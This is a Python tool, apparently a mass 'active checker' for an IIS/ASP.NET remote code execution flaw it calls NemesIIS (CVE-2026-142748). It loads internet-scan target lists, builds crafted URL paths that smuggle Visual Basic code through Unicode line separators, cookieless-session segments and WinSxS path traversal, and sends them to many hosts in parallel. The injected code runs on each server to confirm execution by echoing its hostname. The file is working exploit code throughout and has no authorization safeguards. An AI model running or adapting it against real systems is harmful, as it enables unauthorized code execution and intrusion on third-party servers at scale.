#!/usr/bin/env python3
"""
NemesIIS-CVE-2026-142748 — multi-target FAST active checker
===========================================================
- Active VB marker confirmation (NEMESIIS-RCE:<token>:<hostname>)
- HTTP/1.1 keep-alive raw socket (no 51x TCP handshake per host)
- Parses Content-Length / chunked / idle-stop, exits on marker
- Clean output (only VULN unless --verbose)
"""

import argparse
import concurrent.futures
import datetime
import ipaddress
import json
import os
import re
import socket
import ssl
import sys
import threading
import uuid
from dataclasses import dataclass, field
from urllib.parse import urlsplit

LS = "\u2028"
LQ = "\u201c"
RQ = "\u201d"
RCE_PREFIX = "NEMESIIS-RCE:"
TOKEN_HEADER = "X-NT"
DOTS_DEFAULT = 8
PATHINFO_PAD = "s" * 42
PATHINFO_QUERY = "?x"
WINSXS_PREFIX = "Windows/WinSxS/"
MAX_SEGMENT = 260

SAFE = frozenset(
    "abcdefghijklmnopqrstuvwxyz"
    "ABCDEFGHIJKLMNOPQRSTUVWXYZ"
    "0123456789-._~!$'()*+,;=:@&"
)

_print_lock = threading.Lock()
_verbose = False


def log(msg, force=False):
    if not force and not _verbose:
        return
    with _print_lock:
        print(msg, flush=True)


def log_always(msg):
    with _print_lock:
        print(msg, flush=True)


@dataclass
class Target:
    ip: str
    port: int | None
    name: str
    base_url: str
    base_path: str = ""


@dataclass
class Result:
    ip: str
    port: int | None
    name: str
    base_url: str
    vulnerable: bool = False
    winsxs: str | None = None
    device: str | None = None
    token: str | None = None
    reason: str = ""
    details: dict = field(default_factory=dict)


def parse_ip(raw):
    if raw is None:
        return None
    if isinstance(raw, int):
        try:
            return str(ipaddress.IPv4Address(raw))
        except Exception:
            return str(raw)
    s = str(raw).strip()
    if s.isdigit() and len(s) > 5:
        try:
            v = int(s)
            if 0 <= v <= 0xFFFFFFFF:
                return str(ipaddress.IPv4Address(v))
        except Exception:
            pass
    return s or None


def clean_name(v):
    if not v:
        return ""
    s = re.sub(r"\s+", " ", str(v)).strip()
    return s[:120]


def to_target(entry):
    if isinstance(entry, (str, int)):
        ip = parse_ip(entry)
        if not ip:
            raise ValueError("empty target")
        return Target(ip=ip, port=None, name=ip, base_url=f"http://{ip}")

    if not isinstance(entry, dict):
        raise ValueError(f"unsupported type: {type(entry).__name__}")

    ip = parse_ip(
        entry.get("ip_str") or entry.get("ip") or
        entry.get("host") or entry.get("target")
    )
    if not ip:
        raise ValueError("record has no IP")

    port = entry.get("port")
    if isinstance(port, str) and port.isdigit():
        port = int(port)
    elif not isinstance(port, int):
        port = None

    if "://" in ip:
        u = urlsplit(ip)
        return Target(
            ip=u.hostname or ip, port=u.port, name=u.hostname or ip,
            base_url=f"{u.scheme}://{u.netloc}", base_path=u.path or ""
        )

    ssl_flag = bool(entry.get("ssl") or entry.get("https")) or port in (443, 8443, 4443)
    scheme = "https" if ssl_flag else "http"
    base_url = f"{scheme}://{ip}:{port}" if port else f"{scheme}://{ip}"

    http_obj = entry.get("http") if isinstance(entry.get("http"), dict) else {}
    hostnames = entry.get("hostnames") or []
    domains = entry.get("domains") or []

    cands = []
    if isinstance(hostnames, list) and hostnames:
        cands.append(hostnames[0])
    if isinstance(domains, list) and domains:
        cands.append(domains[0])
    cands += [
        http_obj.get("title"),
        http_obj.get("host"),
        entry.get("title"),
        entry.get("product"),
        entry.get("org"),
        entry.get("isp"),
    ]

    name = None
    for c in cands:
        s = clean_name(c)
        if s:
            name = s
            break
    if not name:
        name = f"{ip}:{port}" if port else ip

    return Target(ip=ip, port=port, name=name, base_url=base_url)


def iter_json_objects(path):
    dec = json.JSONDecoder()
    with open(path, "r", encoding="utf-8-sig", errors="replace") as f:
        buf = ""
        while True:
            chunk = f.read(1 << 20)
            if not chunk:
                break
            buf += chunk
            while True:
                i, n = 0, len(buf)
                while i < n and buf[i] in " \t\r\n":
                    i += 1
                if i >= n:
                    buf = ""
                    break
                try:
                    obj, end = dec.raw_decode(buf, i)
                except json.JSONDecodeError:
                    buf = buf[i:]
                    break
                yield obj
                buf = buf[end:]
        rest = buf.strip()
        if rest:
            obj, _ = dec.raw_decode(rest)
            yield obj


def load_targets(path):
    raw = []
    for obj in iter_json_objects(path):
        if isinstance(obj, list):
            raw.extend(obj)
        elif isinstance(obj, dict) and isinstance(obj.get("targets"), list):
            raw.extend(obj["targets"])
        else:
            raw.append(obj)

    targets, seen, skipped = [], set(), 0
    for e in raw:
        try:
            t = to_target(e)
        except Exception:
            skipped += 1
            continue
        k = (t.ip, t.port)
        if k not in seen:
            seen.add(k)
            targets.append(t)
    if skipped:
        log(f"[!] skipped {skipped} invalid record(s)")
    if not targets:
        raise ValueError("no valid targets")
    return targets


def load_winsxs(path):
    if not path or not os.path.isfile(path):
        return []
    with open(path, "r", encoding="utf-8-sig", errors="replace") as f:
        raw = f.read()
    if raw.lstrip().startswith("["):
        try:
            data = json.loads(raw)
            if isinstance(data, list):
                raw = "\n".join(str(x) for x in data)
        except Exception:
            pass

    carriers = []
    seen = set()
    for line in raw.splitlines():
        s = line.split("#", 1)[0].strip().replace("\\", "/")
        if "/WinSxS/" in s:
            s = s.split("/WinSxS/", 1)[1].strip("/")
        if s and s not in seen:
            seen.add(s)
            carriers.append(s)

    # Smart priority: inbox amd64/x86 first, then others, arm64 last
    def priority(c):
        p = 0
        if "arm64" in c:
            p += 20
        if "amd64" in c or "x64" in c:
            p += 1
        elif "x86" in c:
            p += 2
        if "netfx-" in c:  # in-box carrier
            p -= 3
        if "_4.0.15840" in c or "_4.0.15806" in c or "_4.0.30319" in c:
            p -= 1
        return p

    carriers.sort(key=priority)
    return carriers


# --- exact NemesIIS path + payload -----------------------------------------
def pct(text):
    out = []
    for ch in text:
        if ch in SAFE:
            out.append(ch)
        else:
            for b in ch.encode("utf-8"):
                out.append("%%%02X" % b)
    return "".join(out)


def payload_check_text():
    head = RQ + ",1)"
    body = [
        "Dim r=HttpContext.Current.Response",
        "r.Write(" + LQ + RCE_PREFIX + RQ +
        " & HttpContext.Current.Request.Headers(" + LQ + TOKEN_HEADER + RQ + ")" +
        " & " + LQ + ":" + RQ + " & System.Environment.MachineName)",
        "r.End",
    ]
    lines = [
        head, "#If P=0", "End Sub", "Shared Sub New", *body,
        "End Sub", "Sub R(__ctrl)", "#Const P=1", "#EndIf",
    ]
    return LS.join(lines)


def make_segment(body, nonce):
    seg = body + LS + "'" + nonce
    for bad in ("/", "?", "\\", "\r", "\n", "\x00"):
        if bad in seg:
            raise ValueError(f"forbidden char {bad!r} in payload")
    if '"' in seg:
        raise ValueError("ASCII double quote in payload")
    if len(seg) > MAX_SEGMENT:
        raise ValueError(f"segment too long: {len(seg)} > {MAX_SEGMENT}")
    return seg


def build_path(target_rel, base_path, segment, dots=DOTS_DEFAULT):
    comps = target_rel.split("/")
    depth = 1 + dots + len(comps) + 1
    suffix = "/..." * dots + "/" + target_rel
    return (
        base_path.rstrip("/") + "/(X(A))/" + pct(segment) + suffix +
        "/" + PATHINFO_PAD + "/..?" + "\\.." * depth + PATHINFO_QUERY
    )


# --- Fast keep-alive raw HTTP client ---------------------------------------
class RawHTTPClient:
    def __init__(self, base_url, verify_tls=False):
        u = urlsplit(base_url)
        self.scheme = u.scheme or "http"
        self.host = u.hostname
        self.port = u.port or (443 if self.scheme == "https" else 80)
        self.host_header = u.netloc
        self.verify_tls = verify_tls
        self.sock = None

    def close(self):
        if self.sock:
            try:
                self.sock.close()
            except OSError:
                pass
            self.sock = None

    def connect(self, connect_timeout=3.0):
        self.close()
        sock = socket.create_connection((self.host, self.port), timeout=connect_timeout)
        if self.scheme == "https":
            ctx = ssl.create_default_context()
            if not self.verify_tls:
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE
            sock = ctx.wrap_socket(sock, server_hostname=self.host)
        self.sock = sock

    def _read_until(self, marker: bytes, max_bytes=65536):
        buf = b""
        while marker not in buf and len(buf) < max_bytes:
            data = self.sock.recv(4096)
            if not data:
                break
            buf += data
        return buf

    def request(self, path, headers, read_timeout=4.0, marker_check: bytes | None = None):
        """
        Sends one HTTP/1.1 keep-alive request and reads response smartly.
        Returns (status, resp_headers_dict, body_bytes, marker_found).
        """
        if not self.sock:
            self.connect()

        self.sock.settimeout(read_timeout)

        lines = [
            f"GET {path} HTTP/1.1",
            f"Host: {self.host_header}",
            "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
            "Accept: */*",
            "Accept-Encoding: identity",
            "Connection: keep-alive",
        ]
        for k, v in headers.items():
            lines.append(f"{k}: {v}")
        req = ("\r\n".join(lines) + "\r\n\r\n").encode("ascii")
        self.sock.sendall(req)

        # Read headers
        raw = self._read_until(b"\r\n\r\n", 16384)
        idx = raw.find(b"\r\n\r\n")
        if idx == -1:
            # Server closed or malformed
            body = raw
            found = bool(marker_check and marker_check in body)
            self.close()
            return 0, {}, body, found

        head_bytes = raw[:idx]
        rest = raw[idx + 4:]

        head_lines = head_bytes.decode("latin-1", "replace").split("\r\n")
        status = 0
        if head_lines:
            parts = head_lines[0].split(" ", 2)
            if len(parts) >= 2 and parts[1].isdigit():
                status = int(parts[1])

        rh = {}
        for h in head_lines[1:]:
            if ":" in h:
                k, v = h.split(":", 1)
                rh[k.strip().lower()] = v.strip()

        # If marker already in headers/initial bytes
        if marker_check and marker_check in rest:
            return status, rh, rest, True

        conn_hdr = rh.get("connection", "").lower()
        close_after = "close" in conn_hdr
        clen = rh.get("content-length")
        chunked = "chunked" in rh.get("transfer-encoding", "").lower()

        body = rest
        found = bool(marker_check and marker_check in body)

        if found:
            return status, rh, body, True

        if clen and clen.isdigit():
            need = int(clen)
            # We may already have some
            while len(body) < need:
                try:
                    data = self.sock.recv(min(8192, need - len(body)))
                except socket.timeout:
                    break
                if not data:
                    close_after = True
                    break
                body += data
                if marker_check and marker_check in body:
                    found = True
                    break
        elif chunked:
            # Read until terminating chunk 0\r\n\r\n or timeout
            while not (b"\r\n0\r\n\r\n" in body or body.endswith(b"0\r\n\r\n")):
                try:
                    data = self.sock.recv(8192)
                except socket.timeout:
                    break
                if not data:
                    close_after = True
                    break
                body += data
                if marker_check and marker_check in body:
                    found = True
                    break
        else:
            # No length: short idle read
            self.sock.settimeout(0.4)
            while len(body) < 16384:
                try:
                    data = self.sock.recv(4096)
                except socket.timeout:
                    break
                if not data:
                    close_after = True
                    break
                body += data
                if marker_check and marker_check in body:
                    found = True
                    break

        if close_after:
            self.close()
        return status, rh, body, found


# --- Active check ----------------------------------------------------------
def check_target(t, carriers, timeout, verify_tls=False):
    res = Result(ip=t.ip, port=t.port, name=t.name, base_url=t.base_url)
    body_text = payload_check_text()
    client = RawHTTPClient(t.base_url, verify_tls=verify_tls)

    # Initial connection: if dead -> abort immediately (huge speedup)
    try:
        client.connect(connect_timeout=min(4.0, timeout))
    except Exception as e:
        res.reason = f"connect failed: {type(e).__name__}: {str(e)[:100]}"
        return res

    try:
        for winsxs_dir in carriers:
            nonce = uuid.uuid4().hex[:8]
            token = uuid.uuid4().hex

            try:
                segment = make_segment(body_text, nonce)
            except ValueError as e:
                res.reason = f"payload build error: {e}"
                return res

            target_rel = WINSXS_PREFIX + winsxs_dir + "/default.aspx"
            path = build_path(target_rel, t.base_path, segment)
            marker = (RCE_PREFIX + token + ":").encode("ascii")

            try:
                # Reconnect if server closed keep-alive socket
                if not client.sock:
                    client.connect(connect_timeout=min(3.0, timeout))

                status, rh, body, found = client.request(
                    path,
                    {TOKEN_HEADER: token},
                    read_timeout=timeout,
                    marker_check=marker,
                )
            except (socket.timeout, ConnectionError, OSError) as e:
                # If the first/current connection fails, try one reconnect;
                # if that fails too, abort target to avoid 51x timeouts.
                try:
                    client.connect(connect_timeout=min(3.0, timeout))
                    status, rh, body, found = client.request(
                        path,
                        {TOKEN_HEADER: token},
                        read_timeout=timeout,
                        marker_check=marker,
                    )
                except Exception as e2:
                    res.details.setdefault("errors", []).append(
                        f"{winsxs_dir}: {type(e2).__name__}: {str(e2)[:100]}"
                    )
                    # Abort remaining 50 carriers if host is unreachable
                    res.reason = f"connection lost: {type(e2).__name__}"
                    return res

            if found:
                text = body.decode("latin-1", "replace")
                tail = text.split(marker.decode("ascii"), 1)[1]
                hostname = re.split(r"[\s<>&\"']", tail, maxsplit=1)[0]

                res.vulnerable = True
                res.winsxs = winsxs_dir
                res.device = hostname or winsxs_dir
                res.token = token
                res.reason = (
                    f"marker confirmed via {winsxs_dir}; hostname={res.device}"
                )
                return res

        res.reason = "active marker probe did not confirm vulnerability"
        return res
    finally:
        client.close()


# --- Output ----------------------------------------------------------------
def write_output(path, results, vulnerable, total):
    parent = os.path.dirname(os.path.abspath(path))
    if parent:
        os.makedirs(parent, exist_ok=True)

    if path.lower().endswith(".txt"):
        with open(path, "w", encoding="utf-8") as f:
            for r in vulnerable:
                target = f"{r.ip}:{r.port}" if r.port else r.ip
                f.write(
                    f"{r.device or r.name} | {target} | "
                    f"winsxs={r.winsxs or '-'} | {r.reason}\n"
                )
        return

    payload = {
        "tool": "nemesiis-active-check-fast",
        "scanned_at": datetime.datetime.now(datetime.timezone.utc)
        .strftime("%Y-%m-%dT%H:%M:%SZ"),
        "scan_summary": {
            "total_targets": total,
            "vulnerable_count": len(vulnerable),
        },
        "vulnerable_devices": [
            {
                "ip": r.ip, "port": r.port, "name": r.name,
                "base_url": r.base_url, "vulnerable": r.vulnerable,
                "winsxs": r.winsxs, "device": r.device,
                "token": r.token, "reason": r.reason,
                "details": r.details,
            }
            for r in vulnerable
        ],
    }
    with open(path, "w", encoding="utf-8") as f:
        json.dump(payload, f, indent=2, ensure_ascii=False)


# --- CLI -------------------------------------------------------------------
def main():
    global _verbose
    p = argparse.ArgumentParser(
        description="Fast active checker for CVE-2026-142748 (NemesIIS)"
    )
    p.add_argument("--targets", "-t", required=True)
    p.add_argument("--output", "-o", required=True)
    p.add_argument("--winsxs", default=os.path.join(
        os.path.dirname(os.path.abspath(__file__)), "winsxs.txt"))
    p.add_argument("--threads", "-T", type=int, default=32)
    p.add_argument("--timeout", type=float, default=6.0)
    p.add_argument("--verify-tls", action="store_true")
    p.add_argument("--only-vulnerable", "-v", action="store_true")
    p.add_argument("--verbose", action="store_true",
                   help="Show non-vulnerable/failed lines too")
    args = p.parse_args()
    _verbose = args.verbose

    targets = load_targets(args.targets)
    carriers = load_winsxs(args.winsxs)

    if not carriers:
        log_always(f"[!] no WinSxS carriers loaded from {args.winsxs}")
        return 2

    log_always(f"[*] targets: {len(targets)}")
    log_always(f"[*] WinSxS carriers: {len(carriers)}")
    log_always(f"[*] timeout: {args.timeout}s, threads: {args.threads}")

    results, vulnerable = [], []

    def work(t):
        return check_target(t, carriers, args.timeout, args.verify_tls)

    with concurrent.futures.ThreadPoolExecutor(max_workers=args.threads) as pool:
        futures = [pool.submit(work, t) for t in targets]
        for i, fut in enumerate(concurrent.futures.as_completed(futures), 1):
            try:
                res = fut.result()
            except Exception as e:
                log_always(f"[ERR] {e}")
                continue

            results.append(res)
            if res.vulnerable:
                vulnerable.append(res)
                tgt = f"{res.ip}:{res.port}" if res.port else res.ip
                log_always(
                    f"[VULN] {i:>5}/{len(targets)} {tgt:<22} {res.reason}"
                )
            else:
                log(f"[    ] {i:>5}/{len(targets)} {res.ip:<18} {res.reason[:90]}")

    vulnerable.sort(key=lambda r: (r.device or r.name or "", r.ip))
    write_output(args.output, results, vulnerable, len(targets))

    log_always("")
    log_always(f"[*] vulnerable: {len(vulnerable)}/{len(targets)}")
    log_always(f"[*] output: {args.output}")
    return 0


if __name__ == "__main__":
    sys.exit(main())